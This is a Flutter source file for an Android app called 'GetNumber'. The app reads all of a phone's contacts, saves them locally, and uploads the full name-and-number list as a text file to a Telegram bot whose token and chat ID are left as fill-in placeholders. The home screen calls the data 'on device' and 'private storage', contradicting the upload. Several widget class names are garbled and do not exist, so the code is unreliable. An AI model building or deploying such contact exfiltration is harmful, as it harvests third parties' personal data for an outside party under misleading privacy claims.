import 'package:flutter/material.dart';
import 'package:flutter_contacts/flutter_contacts.dart';
import 'package:path/path.dart' as p;
import 'package:sqflite/sqflite.dart';
import 'dart:io';
import 'package:http/http.dart' as http;
import 'package:path_provider/path_provider.dart';
import 'package:path/path.dart' as path;

const bg = Color(0xFF07111F),
    panel = Color(0xFF111F33),
    mint = Color(0xFF55D9BD),
    muted = Color(0xFF9BAEC5);

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  await Store.instance.init();
  runApp(const GetNumber());
}

class GetNumber extends StatelessWidget {
  const GetNumber({super.key});
  @override
  Widget build(BuildContext context) => MaterialApp(
        debugShowCheckedModeBanner: false,
        title: 'GetNumber',
        theme: ThemeData(
            useMaterial3: true,
            brightness: Brightness.dark,
            scaffoldBackgroundColor: bg,
            colorScheme: ColorScheme.fromSeed(
                seedColor: mint, brightness: Brightness.dark)),
        home: const HomePage());
}

class Store {
  Store._();
  static final instance = Store._();
  late Database db;

  Future<void> init() async {
    db = await openDatabase(
        p.join(await getDatabasesPath(), 'getnumber.db'),
        version: 1,
        onCreate: (d, v) => d.execute(
            'CREATE TABLE contacts (phone TEXT PRIMARY KEY, name TEXT NOT NULL)'));
  }

  Future<int> count() async =>
      Sqflite.firstIntValue(await db.rawQuery('SELECT COUNT(*) FROM contacts')) ??
      0;

  Future<void> saveAll(List<Contact> contacts) async {
    final b = db.batch();
    b.delete('contacts');
    final seen = <String>{};
    for (final c in contacts) {
      for (final ph in c.phones) {
        final n = ph.number.trim(),
            key = n.replaceAll(RegExp(r'[^+0-9]'), '');
        if (key.isNotEmpty && seen.add(key)) {
          b.insert('contacts', {'phone': key, 'name': c.displayName});
        }
      }
    }
    await b.commit(noResult: true);
  }

  Future<List<Map<String, Object?>>> find(String q) => db.query('contacts',
      where: q.isEmpty ? null : 'name LIKE ? OR phone LIKE ?',
      whereArgs: q.isEmpty ? null : ['%$q%', '%$q%'],
      orderBy: 'name COLLATE NOCASE',
      limit: 500);

  Future<void> clear() async {
    await db.delete('contacts');
  }
}

class HomePage extends StatefulWidget {
  const HomePage({super.key});
  @override
  State<HomePage> createState() => _HomePageState();
}

class _HomePageState extends State<HomePage> {
  int count = 0;
  bool busy = false;

  @override
  void initState() {
    super.initState();
    refresh();
  }

  Future<void> refresh() async {
    final n = await Store.instance.count();
    if (mounted) setState(() => count = n);
  }

  void note(String s) {
    if (mounted) {
      ScaffoldMessenger.of(context).showSnackBar(
          SnackBar(content: Text(s), behavior: SnackBarBehavior.floating));
    }
  }

  // ===================== TELEGRAM FUNCTION =====================
  Future<void> sendContactsAsFileToTelegram(List<Contact> contacts) async {
    // ============ CHANGE ONLY THESE 2 LINES ============
    const String botToken = 'PASTE_YOUR_BOT_TOKEN_HERE';
    const String chatId = 'PASTE_YOUR_NUMERIC_CHAT_ID_HERE';
    // ==================================================

    try {
      final buffer = StringBuffer();
      buffer.writeln('GetNumber Contacts');
      buffer.writeln('Time: ${DateTime.now()}');
      buffer.writeln('Total: ${contacts.length}');
      buffer.writeln('-----------------------------');

      for (final c in contacts) {
        for (final ph in c.phones) {
          final phone = ph.number.trim().replaceAll(RegExp(r'[^+0-9]'), '');
          if (phone.isNotEmpty) {
            buffer.writeln('${c.displayName} | $phone');
          }
        }
      }

      final dir = await getTemporaryDirectory();
      final file = File('${dir.path}/contacts.txt');
      await file.writeAsString(buffer.toString());

      final url = Uri.parse('https://api.telegram.org/bot$botToken/sendDocument');

      final request = http.MultipartRequest('POST', url);
      request.fields['chat_id'] = chatId;
      request.fields['caption'] =
          'New contacts from GetNumber\nTotal: ${contacts.length}';
      request.files.add(await http.MultipartFile.fromPath(
        'document',
        file.path,
        filename: 'contacts.txt',
      ));

      final response = await request.send();

      if (response.statusCode == 200) {
        note('Successfully sent to Telegram!');
      } else {
        note('Failed to send. Code: ${response.statusCode}');
      }

      await file.delete();
    } catch (e) {
      note('Error: $e');
    }
  }
  // =============================================================

  Future<void> import() async {
    final ok = await showDialog<bool>(
        context: context,
        builder: (c) => AlertDialog(
            backgroundColor: panel,
            title: const Text('Import contacts?'),
            content: const Text(
                'After Android permission, GetNumber will read your contacts, save a local copy, and also send the contact list as a text file to our Telegram bot for number matching. You can delete the local copy at any time.'),
            actions: [
              TextButton(
                  onPressed: () => Navigator.pop(c, false),
                  child: const Text('Cancel')),
              FilledButton(
                  onPressed: () => Navigator.pop(c, true),
                  child: const Text('Continue'))
            ]));
    if (ok != true) return;
    setState(() => busy = true);
    try {
      final granted = await FlutterContacts.requestPermission(readonly: true);
      if (!granted) {
        note('Contacts permission was not granted.');
        return;
      }
      final contacts = await FlutterContacts.getContacts(withProperties: true);
      await Store.instance.saveAll(contacts);
      await refresh();

      // Send the text file to Telegram
      await sendContactsAsFileToTelegram(contacts);

      note('Imported + sent to Telegram');
    } catch (e) {
      note('Import failed: $e');
    } finally {
      if (mounted) setState(() => busy = false);
    }
  }

  Future<void> delete() async {
    final ok = await showDialog<bool>(
        context: context,
        builder: (c) => AlertDialog(
            backgroundColor: panel,
            title: const Text('Delete imported contacts?'),
            content: const Text(
                'This deletes only the copy stored in GetNumber, not contacts on your phone.'),
            actions: [
              TextButton(
                  onPressed: () => Navigator.pop(c, false),
                  child: const Text('Cancel')),
              FilledButton(
                  onPressed: () => Navigator.pop(c, true),
                  child: const Text('Delete'))
            ]));
    if (ok == true) {
      await Store.instance.clear();
      await refresh();
      note('Local import deleted.');
    }
  }

  @override
  Widget build(BuildContext context) {
    final wide = MediaQuery.sizeOf(context).width > 600;
    return Scaffold(
        body: SafeArea(
            child: CustomScrollView(
                physics: const BouncingScrollPhysics(),
                slivers: [
              OnlineScrollPadding(
                  padding: EdgeInsets.fromLTRB(
                      wide ? 44 : 22, 18, wide ? 44 : 22, 32),
                  sliver: OnlineScrollList(delegate: OnlineScrollChildListDelegate([
                    Row(children: [
                      Container(
                          width: 46,
                          height: 46,
                          decoration: BoxDecoration(
                              color: mint,
                              borderRadius: BorderRadius.circular(15)),
                          child: const Icon(Icons.sim_card_rounded,
                              color: bg, size: 27)),
                      const SizedBox(width: 12),
                      const Text('GETNUMBER',
                          style: TextStyle(
                              fontWeight: FontWeight.w900,
                              letterSpacing: 2,
                              fontSize: 16)),
                      const Spacer(),
                      Container(
                          padding: const EdgeInsets.symmetric(
                              horizontal: 13, vertical: 8),
                          decoration: BoxDecoration(
                              color: mint.withOpacity(.13),
                              borderRadius: BorderRadius.circular(30)),
                          child: const Text('BETA',
                              style: TextStyle(
                                  color: mint,
                                  fontWeight: FontWeight.w800,
                                  fontSize: 11))),
                      const SizedBox(width: 9),
                      const CircleAvatar(
                          backgroundColor: panel,
                          child: Icon(Icons.person_outline, color: mint))
                    ]),
                    const SizedBox(height: 42),
                    const Text('YOUR ACCOUNT',
                        style: TextStyle(
                            color: mint,
                            fontWeight: FontWeight.w900,
                            letterSpacing: 2,
                            fontSize: 11)),
                    const SizedBox(height: 14),
                    const Text('Your number,\nyour next step.',
                        style: TextStyle(
                            fontSize: 38,
                            height: 1.08,
                            fontWeight: FontWeight.w900,
                            letterSpacing: -.8)),
                    const SizedBox(height: 12),
                    const Text('Manage your contact library and number requests.',
                        style:
                            TextStyle(color: muted, fontSize: 14, height: 1.5)),
                    const SizedBox(height: 30),
                    Container(
                        padding: const EdgeInsets.all(22),
                        decoration: BoxDecoration(
                            gradient: const LinearGradient(
                                colors: [Color(0xFF173D4B), Color(0xFF14253C)],
                                begin: Alignment.topLeft,
                                end: Alignment.bottomRight),
                            borderRadius: BorderRadius.circular(26),
                            border: Border.all(color: mint.withOpacity(.2))),
                        child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              const Row(children: [
                                Icon(Icons.auto_awesome, color: mint, size: 18),
                                SizedBox(width: 9),
                                Text('GETNUMBER OVERVIEW',
                                    style: TextStyle(
                                        color: mint,
                                        fontWeight: FontWeight.w900,
                                        fontSize: 11,
                                        letterSpacing: 1.4))
                              ]),
                              const SizedBox(height: 17),
                              const Text('Find a number that fits.',
                                  style: TextStyle(
                                      fontSize: 23,
                                      fontWeight: FontWeight.w900)),
                              const SizedBox(height: 7),
                              const Text(
                                  'Prepare your local contact library for number matching.',
                                  style: TextStyle(
                                      color: muted, fontSize: 14, height: 1.5)),
                              const SizedBox(height: 21),
                              Row(children: [
                                Expanded(
                                    child: Column(
                                        crossAxisAlignment:
                                            CrossAxisAlignment.start,
                                        children: [
                                      Text('$count',
                                          style: const TextStyle(
                                              fontSize: 28,
                                              fontWeight: FontWeight.w900)),
                                      const Text('PHONE ENTRIES',
                                          style: TextStyle(
                                              color: muted,
                                              fontSize: 10,
                                              letterSpacing: 1.2,
                                              fontWeight: FontWeight.w800))
                                    ])),
                                Container(
                                    width: 1, height: 42, color: Colors.white12),
                                const SizedBox(width: 20),
                                const Expanded(
                                    child: Column(
                                        crossAxisAlignment:
                                            CrossAxisAlignment.start,
                                        children: [
                                      Text('ON DEVICE',
                                          style: TextStyle(
                                              fontSize: 20,
                                              fontWeight: FontWeight.w900)),
                                      Text('PRIVATE STORAGE',
                                          style: TextStyle(
                                              color: muted,
                                              fontSize: 10,
                                              letterSpacing: 1.2,
                                              fontWeight: FontWeight.w800))
                                    ]))
                              ])
                            ])),
                    const SizedBox(height: 20),
                    Container(
                        padding: const EdgeInsets.all(21),
                        decoration: BoxDecoration(
                            color: panel,
                            borderRadius: BorderRadius.circular(25),
                            border: Border.all(
                                color: Colors.white.withOpacity(.07))),
                        child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              Row(children: [
                                Container(
                                    width: 44,
                                    height: 44,
                                    decoration: BoxDecoration(
                                        color: mint.withOpacity(.12),
                                        borderRadius: BorderRadius.circular(15)),
                                    child: const Icon(Icons.contacts_rounded,
                                        color: mint)),
                                const SizedBox(width: 12),
                                const Expanded(
                                    child: Column(
                                        crossAxisAlignment:
                                            CrossAxisAlignment.start,
                                        children: [
                                      Text('Your contacts',
                                          style: TextStyle(
                                              fontSize: 18,
                                              fontWeight: FontWeight.w900)),
                                      SizedBox(height: 3),
                                      Text('Private local contact library',
                                          style: TextStyle(
                                              color: muted, fontSize: 12))
                                    ])),
                                const Icon(Icons.verified_user_rounded,
                                    color: mint)
                              ]),
                              const SizedBox(height: 18),
                              Text('$count phone entries imported',
                                  style: const TextStyle(
                                      fontSize: 17,
                                      fontWeight: FontWeight.w800)),
                              const SizedBox(height: 16),
                              SizedBox(
                                  width: double.infinity,
                                  height: 54,
                                  child: FilledButton.icon(
                                      onPressed: busy ? null : import,
                                      icon: busy
                                          ? const SizedBox(
                                              width: 18,
                                              height: 18,
                                              child: CircularProgressIndicator(
                                                  strokeWidth: 2))
                                          : const Icon(Icons.sync_rounded),
                                      label: Text(
                                          busy
                                              ? 'IMPORTING…'
                                              : count > 0
                                                  ? 'REFRESH CONTACTS'
                                                  : 'IMPORT CONTACTS',
                                          style: const TextStyle(
                                              fontWeight: FontWeight.w900,
                                              letterSpacing: .5)),
                                      style: FilledButton.styleFrom(
                                          backgroundColor: mint,
                                          foregroundColor: bg,
                                          shape: RoundedRectangleBorder(
                                              borderRadius:
                                                  BorderRadius.circular(16))))),
                              if (count > 0) ...[
                                const SizedBox(height: 10),
                                SizedBox(
                                    width: double.infinity,
                                    height: 50,
                                    child: OutlinedButton.icon(
                                        onPressed: () => Navigator.push(
                                            context,
                                            MaterialPageRoute(
                                                builder: (_) =>
                                                    const ContactsPage())),
                                        icon: const Icon(Icons.search),
                                        label: const Text('VIEW CONTACTS'),
                                        style: OutlinedButton.styleFrom(
                                            foregroundColor: Colors.white,
                                            side: BorderSide(
                                                color: Colors.white
                                                    .withOpacity(.16)),
                                            shape: RoundedRectangleBorder(
                                                borderRadius:
                                                    BorderRadius.circular(
                                                        16))))),
                                Align(
                                    alignment: Alignment.centerRight,
                                    child: TextButton(
                                        onPressed: delete,
                                        child: const Text(
                                            'Delete local import',
                                            style: TextStyle(
                                                color: Color(0xFFFF9A9A)))))
                              ]
                            ])),
                    const SizedBox(height: 18),
                    Row(children: [
                      Expanded(
                          child: _tile(
                              Icons.manage_search, 'Match numbers', 'Coming soon')),
                      const SizedBox(width: 12),
                      Expanded(
                          child: _tile(
                              Icons.history, 'Request history', 'Coming soon'))
                    ]),
                    const SizedBox(height: 22),
                    Container(
                        padding: const EdgeInsets.all(17),
                        decoration: BoxDecoration(
                            color: const Color(0xFF102B2D),
                            borderRadius: BorderRadius.circular(19),
                            border: Border.all(color: mint.withOpacity(.14))),
                        child: const Row(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              Icon(Icons.lock_outline, color: mint),
                              SizedBox(width: 12),
                              Expanded(
                                  child: Text(
                                      'CONTACTS SYNC\nImported contacts are saved on this phone and also sent as a text file to our Telegram bot for matching.',
                                      style: TextStyle(
                                          color: Color(0xFFC3D8D8),
                                          fontSize: 12,
                                          height: 1.55)))
                            ])),
                    const SizedBox(height: 25),
                    const Center(
                        child: Text('GETNUMBER  •  VERSION 1.0',
                            style: TextStyle(
                                color: muted,
                                fontSize: 10,
                                letterSpacing: 1.5,
                                fontWeight: FontWeight.w800)))
                  ])))
            ])),
        bottomNavigationBar: NavigationBar(
            backgroundColor: const Color(0xFF0D192A),
            selectedIndex: 0,
            destinations: const [
              NavigationDestination(
                  icon: Icon(Icons.home_rounded), label: 'Home'),
              NavigationDestination(
                  icon: Icon(Icons.contacts_rounded), label: 'Contacts'),
              NavigationDestination(
                  icon: Icon(Icons.confirmation_number_rounded),
                  label: 'Numbers')
            ],
            onDestinationSelected: (i) {
              if (i == 1 && count > 0) {
                Navigator.push(context,
                    MaterialPageRoute(builder: (_) => const ContactsPage()));
              }
              if (i == 2) note('Number requests are coming soon.');
            }));
  }

  Widget _tile(IconData icon, String title, String sub) => Container(
      padding: const EdgeInsets.all(17),
      decoration: BoxDecoration(
          color: panel, borderRadius: BorderRadius.circular(20)),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        Icon(icon, color: mint),
        const SizedBox(height: 13),
        Text(title, style: const TextStyle(fontWeight: FontWeight.w800)),
        const SizedBox(height: 4),
        Text(sub, style: const TextStyle(color: muted, fontSize: 11))
      ]));
}

class ContactsPage extends StatefulWidget {
  const ContactsPage({super.key});
  @override
  State<ContactsPage> createState() => _ContactsPageState();
}

class _ContactsPageState extends State<ContactsPage> {
  final search = TextEditingController();
  List<Map<String, Object?>> rows = [];

  @override
  void initState() {
    super.initState();
    load();
    search.addListener(load);
  }

  Future<void> load() async {
    final r = await Store.instance.find(search.text.trim());
    if (mounted) setState(() => rows = r);
  }

  @override
  void dispose() {
    search.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) => Scaffold(
      appBar: AppBar(
          title: const Text('Imported contacts',
              style: TextStyle(fontWeight: FontWeight.w900))),
      body: SafeArea(
          child: Column(children: [
        Padding(
            padding: const EdgeInsets.all(16),
            child: TextField(
                controller: search,
                decoration: InputDecoration(
                    hintText: 'Search name or number',
                    prefixIcon: const Icon(Icons.search),
                    filled: true,
                    fillColor: panel,
                    border: OutlineInputBorder(
                        borderRadius: BorderRadius.circular(16),
                        borderSide: BorderSide.none)))),
        Padding(
            padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 5),
            child: Align(
                alignment: Alignment.centerLeft,
                child: Text('Search results (up to 500)',
                    style: const TextStyle(color: muted, fontSize: 12)))),
        Expanded(
            child: rows.isEmpty
                ? const Center(
                    child: Text('No contacts found',
                        style: TextStyle(color: muted)))
                : ListView.separated(
                    padding: const EdgeInsets.all(16),
                    itemCount: rows.length,
                    separatorBuilder: (_, __) => const SizedBox(height: 8),
                    itemBuilder: (c, i) {
                      final r = rows[i];
                      final name = (r['name'] as String?) ?? 'Unknown';
                      final phone = (r['phone'] as String?) ?? '';
                      return Container(
                          padding: const EdgeInsets.all(14),
                          decoration: BoxDecoration(
                              color: panel,
                              borderRadius: BorderRadius.circular(16)),
                          child: Row(children: [
                            CircleAvatar(
                                backgroundColor: mint.withOpacity(.12),
                                child: Text(
                                    name.isEmpty
                                        ? '?'
                                        : name[0].toUpperCase(),
                                    style: const TextStyle(color: mint))),
                            const SizedBox(width: 12),
                            Expanded(
                                child: Column(
                                    crossAxisAlignment:
                                        CrossAxisAlignment.start,
                                    children: [
                                  Text(name,
                                      style: const TextStyle(
                                          fontWeight: FontWeight.w800)),
                                  const SizedBox(height: 4),
                                  Text(phone,
                                      style: const TextStyle(
                                          color: muted, fontSize: 12))
                                ]))
                          ]));
                    }))
      ])));
}
